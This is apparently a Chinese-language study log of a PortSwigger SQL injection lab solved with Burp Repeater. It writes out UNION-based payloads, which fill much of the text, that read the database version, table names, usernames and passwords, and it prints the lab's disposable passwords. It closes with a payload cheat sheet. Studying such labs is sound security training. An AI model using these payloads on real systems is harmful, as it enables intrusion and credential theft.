# 2026-12-10 用 Burp Repeater 做数据库侦察

## 一、今天做了什么

用 Burp Suite 的 **Repeater** 重做 PortSwigger Lab 4，并走完完整的数据库侦察链：

```
确认注入 → 查版本 → 查表名 → 查列名/数据
```

## 二、Repeater 操作流程

### 1. 抓请求

1. Firefox 打开目标 lab，点任意分类
2. Burp → **Proxy** → **HTTP history**
3. 找 `GET /filter?category=...` 那条
4. **右键 → Send to Repeater**

### 2. 改请求

切到顶部 **Repeater** 标签：

```
GET /filter?category=Gifts HTTP/2
Host: ...
```

把 `Gifts` 换成 payload。

### 3. 发送

点 **Send**，右侧看 Response。

### 4. 为什么用 Repeater

| 方式 | 改一次 payload | 适合 |
|---|---|---|
| 地址栏 | 改 URL → 回车 → 看页面 | 试 1-2 次 |
| Repeater | 改文本 → Send → 看响应 | **反复试几十次** |

Repeater 里可以直接写 `'` 和空格，**不用手动 URL 编码**；Cookie/Session 自动带上。

## 三、五步侦察链

### 第 1 步：确认注入

```
GET /filter?category=Gifts' UNION SELECT NULL,NULL-- HTTP/2
```

响应 `HTTP/2 200 OK` → 2 列，可以 UNION。

### 第 2 步：查数据库版本

```
GET /filter?category=Gifts' UNION SELECT NULL,version()-- HTTP/2
```

结果：

```
PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu,
compiled by gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit
```

**结论：PortSwigger 实验环境是 PostgreSQL，不是 MySQL。**

| | MySQL | PostgreSQL |
|---|---|---|
| 版本函数 | `version()` | `version()` |
| 元数据表 | `information_schema.tables` | `information_schema.tables` |
| 另一元数据 | — | `pg_catalog.pg_tables` |
| 表结构 | `information_schema.columns` | `information_schema.columns` |

### 第 3 步：查表名

```
GET /filter?category=Gifts' UNION SELECT NULL,table_name::text FROM information_schema.tables-- HTTP/2
```

结果：几十个表名，其中有 **`users`**。

> `::text` 是 PostgreSQL 的类型转换语法，等价于 MySQL 的 `CAST(x AS CHAR)`。
> `information_schema.tables.table_name` 是 `sql_identifier` 类型，UNION 时需要转成 `text`。

### 第 4 步：查用户名

```
GET /filter?category=Gifts' UNION SELECT NULL,username FROM users-- HTTP/2
```

结果：

```
administrator
carlos
wiener
```

### 第 5 步：查密码

```
GET /filter?category=Gifts' UNION SELECT NULL,password FROM users-- HTTP/2
```

结果（本次 lab 实例）：

```
5rev8ott0d0so2d3q4bu
ezvm14778mppzz83ts8
fj1lmiwoxlofc3xh2y0c
```

> 密码每次新开 lab 会变，这里只记录方法，不记录真实凭据。

## 四、完整攻击链

```
1. ORDER BY N        → 确定列数
2. UNION SELECT NULL → 确认回显位
3. version()         → 数据库类型和版本
4. information_schema.tables  → 表名
5. information_schema.columns → 列名
6. SELECT 目标列      → 数据
```

## 五、踩坑记录

### 坑 1：请求行被拆成多行 → 500

**现象**：

```
GET /filter?category=Gifts' UNION
SELECT NULL,column_name::text FROM information_schema.columns WHERE table_nam
e='users'-- HTTP/2
```

**原因**：在 Repeater 里编辑时按了回车，HTTP 请求行中间不能有换行。

**修复**：

- 只改 `category=` 后面的值，**不要按回车**
- 或者 `Ctrl+A` 全选删除，一次性粘贴完整的一行
- 用 **Raw** 视图确认真实字节

### 坑 2：分类名用错

`Lifestyle` 是 **Lab 3** 的分类，**Lab 4** 里不存在。

Lab 4 的分类：`All` / `Clothing, shoes and accessories` / `Corporate gifts` / `Food & Drink` / `Gifts` / `Tech gifts`。

**用不存在的分类，原查询返回空集，UNION 行为可能不符合预期。**

### 坑 3：`table_name='users'` 返回空

`information_schema.columns.table_name` 是 `sql_identifier` 类型。

直接比较可能不匹配，改用：

```sql
WHERE table_name::text = 'users'
```

或者干脆先 `UNION SELECT NULL,table_name::text` 拿到表名，再直接 `FROM users`。

### 坑 4：看到 200 就以为成功

请求行坏了时，服务器可能返回默认页面（200），内容却是普通商店页。

**判断标准：看 Response 里有没有目标数据，不是只看状态码。**

## 六、命令速查

```
# 1. 确认列数
GET /filter?category=Gifts' UNION SELECT NULL,NULL-- HTTP/2

# 2. 查版本
GET /filter?category=Gifts' UNION SELECT NULL,version()-- HTTP/2

# 3. 查表名
GET /filter?category=Gifts' UNION SELECT NULL,table_name::text FROM information_schema.tables-- HTTP/2

# 4. 查用户名
GET /filter?category=Gifts' UNION SELECT NULL,username FROM users-- HTTP/2

# 5. 查密码
GET /filter?category=Gifts' UNION SELECT NULL,password FROM users-- HTTP/2
```

## 七、下一步

- 用 Burp **Intruder** 练盲注（布尔/时间）
- 继续 PortSwigger 的 SQL 注入系列（查版本、查表结构、盲注）
- 把 Repeater 练到不用想就能操作
